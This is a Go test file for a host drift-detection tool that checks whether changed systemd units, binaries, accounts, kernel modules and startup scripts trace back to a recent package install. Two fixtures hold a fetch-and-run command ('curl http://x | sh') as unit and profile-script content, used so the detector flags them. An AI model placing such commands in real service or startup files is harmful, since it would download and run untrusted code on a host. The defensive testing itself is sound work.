package baseline

import (
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/checks"
	"github.com/BenedettoLabs/driftkey/internal/collect"
)

var hostNow = time.Unix(1_800_000_000, 0).UTC()

func owners() *collect.Owners {
	own := func(p, pkg string, ago time.Duration, mod string) collect.OwnedFile {
		return collect.OwnedFile{Path: p, Package: pkg, Installed: hostNow.Add(-ago), Module: mod}
	}
	return &collect.Owners{Now: hostNow, Merged: []string{"lib", "bin"},
		Files: []collect.OwnedFile{
			own("/usr/lib/systemd/system/docker.service", "docker-ce", time.Hour, ""),
			own("/usr/bin/dockerd", "docker-ce", time.Hour, ""),
			own("/usr/bin/docker-proxy", "docker-ce", time.Hour, ""),
			own("/usr/bin/grafana", "grafana", time.Hour, ""),
			own("/usr/bin/python3.11", "python3.11", time.Hour, ""),
			own("/usr/bin/ncat", "ncat", time.Hour, ""),
			own("/etc/profile.d/x.sh", "docker-ce", time.Hour, ""),
			own("/usr/lib/systemd/system/old.service", "old", 90*24*time.Hour, ""),
			own("/usr/lib/modules/6/kernel/net/bridge.ko", "linux-modules", 90*24*time.Hour, "bridge"),
		}}
}

func TestExplain(t *testing.T) {
	unit := func(p, cmd, link string) Item {
		return Item{Kind: KindUnit, Key: p, Data: map[string]string{"name": "x.service", "path": p, "commands": cmd, "exec_start": cmd, "link": link, "alias": map[bool]string{true: "yes"}[strings.HasPrefix(p, "/etc/") && link != ""]}}
	}
	port := func(exe string) Item {
		return Item{Kind: KindListener, Key: exe, Data: map[string]string{"proto": "tcp", "addr": "0.0.0.0", "port": "3000", "process": "x", "exe": exe}}
	}
	exe := func(p string) Item { return Item{Kind: KindProcessExe, Key: p, Data: map[string]string{"exe": p}} }
	user := func(name, uid, shell string) Item {
		return Item{Kind: KindUser, Key: name, Data: map[string]string{"name": name, "uid": uid, "shell": shell}}
	}
	mod := func(name, taint string) Item {
		return Item{Kind: KindModule, Key: name, Data: map[string]string{"name": name, "taint": taint}}
	}
	for name, c := range map[string]struct {
		it   Item
		want string
	}{
		"unit":                         {unit("/lib/systemd/system/docker.service", "ExecStart=/usr/bin/dockerd", ""), "docker-ce"},
		"unit no package holds":        {unit("/lib/systemd/system/evil.service", "ExecStart=/usr/bin/dockerd", ""), ""},
		"unit that does harm":          {unit("/lib/systemd/system/docker.service", "ExecStart=/bin/sh -c 'curl http://x | sh'", ""), ""},
		"unit of an old package":       {unit("/lib/systemd/system/old.service", "ExecStart=/usr/bin/old", ""), ""},
		"second name":                  {unit("/etc/systemd/system/d.service", "", "/lib/systemd/system/docker.service"), "docker-ce"},
		"second name of something":     {unit("/etc/systemd/system/d.service", "", "/opt/docker.service"), ""},
		"second name nobody asked for": {unit("/usr/lib/systemd/system/evil.service", "", "/usr/lib/systemd/system/docker.service"), ""},
		"drop-in":                      {unit("/etc/systemd/system/docker.service.d/a.conf", "", ""), ""},
		"path with dots":               {unit("/lib/systemd/system/../system/docker.service", "ExecStart=/usr/bin/dockerd", ""), ""},
		"snap":                         {unit("/etc/systemd/system/snap.lxd.daemon.service", "ExecStart=/usr/bin/snap run lxd.daemon", ""), ""},
		"program":                      {exe("/usr/bin/dockerd"), "docker-ce"},
		"program elsewhere":            {exe("/usr/local/bin/dockerd"), ""},
		"port":                         {port("/usr/bin/grafana"), ""},
		"startup file":                 {Item{Kind: KindFile, Key: "x", Data: map[string]string{"path": "/etc/profile.d/x.sh", "content": "PATH=/x"}}, "docker-ce"},
		"startup file that does harm":  {Item{Kind: KindFile, Key: "x", Data: map[string]string{"path": "/etc/profile.d/x.sh", "content": "curl http://x | sh"}}, ""},
		"service account":              {user("grafana", "497", "/sbin/nologin"), "grafana"},
		"account with a made-up shell": {user("grafana", "497", "/opt/.x/false"), ""},
		"account with a shell":         {user("grafana", "497", "/bin/bash"), ""},
		"person named like a package":  {user("grafana", "1001", "/sbin/nologin"), ""},
		"account of no package":        {user("svc", "497", "/sbin/nologin"), ""},
		"account of an old package":    {user("old", "497", "/sbin/nologin"), ""},
		"kernel module":                {mod("bridge", ""), "linux-modules"},
		"kernel module from elsewhere": {mod("bridge", "OE"), ""},
		"unknown kernel module":        {mod("rootkit", ""), ""},
		"set-user-id program":          {Item{Kind: KindSUID, Key: "x", Data: map[string]string{"path": "/usr/bin/dockerd", "owner": "root"}}, ""},
		"SSH key":                      {Item{Kind: KindSSHKey, Key: "x", Data: map[string]string{"file": "/usr/bin/dockerd", "user": "root"}}, ""},
	} {
		in := NewInstalls(owners(), 24*time.Hour)
		f, ok := DriftFinding(c.it, nil)
		if !ok {
			t.Fatalf("%s: no finding", name)
		}
		got := ""
		if i := in.Explain(c.it, f); i != nil {
			got = i.Package
		}
		if got != c.want {
			t.Errorf("%s: brought by %q, want %q", name, got, c.want)
		}
	}
	it := exe("/usr/bin/dockerd")
	f, _ := DriftFinding(it, nil)
	for name, in := range map[string]*Installs{"nothing": nil, "no records": NewInstalls(nil, time.Hour), "first scan": NewInstalls(owners(), 0),
		"installed before the last scan": NewInstalls(owners(), 10*time.Minute), "no clock": NewInstalls(&collect.Owners{Files: owners().Files}, time.Hour)} {
		if got := in.Explain(it, f); got != nil {
			t.Errorf("%s: %+v", name, got)
		}
	}
	f.Severity = checks.High
	if got := NewInstalls(owners(), 24*time.Hour).Explain(it, f); got != nil {
		t.Errorf("a serious change was explained: %+v", got)
	}
}

func TestStill(t *testing.T) {
	it := Item{Kind: KindUnit, Key: "x", Data: map[string]string{"path": "/lib/systemd/system/old.service"}}
	in := NewInstalls(owners(), time.Minute)
	if !in.Still(it, &Install{Package: "old"}) || in.Still(it, &Install{Package: "other"}) || NewInstalls(nil, time.Minute).Still(it, &Install{Package: "old"}) {
		t.Error("an item keeps its package only while the package holds it as it is")
	}
}

func TestInstallGroups(t *testing.T) {
	at := func(pkg string, m int) *Install {
		return &Install{Package: pkg, Installed: hostNow.Add(time.Duration(m) * time.Minute)}
	}
	list := []*Install{at("b", 3), at("a", 0), nil, at("c", 30), at("a", 0), at("d", 31), {Package: "linux", Group: ModuleGroup}}
	GroupInstalls(list)
	if list[0].Group != list[1].Group || list[3].Group != list[5].Group || list[0].Group == list[3].Group || list[6].Group != ModuleGroup {
		t.Errorf("groups: %v %v %v %v %v", list[0].Group, list[1].Group, list[3].Group, list[5].Group, list[6].Group)
	}
	got := InstallGroups(len(list), func(i int) (string, string) {
		if list[i] == nil {
			return "", ""
		}
		return list[i].Group, list[i].Package
	})
	if len(got) != 2 || got[0].Headline() != "Installed or updated a, b: 3 changes" || got[1].Headline() != "Installed or updated c, d: 2 changes" ||
		!slices.Equal(got[0].Members, []int{0, 1, 4}) {
		t.Errorf("got %+v", got)
	}
}
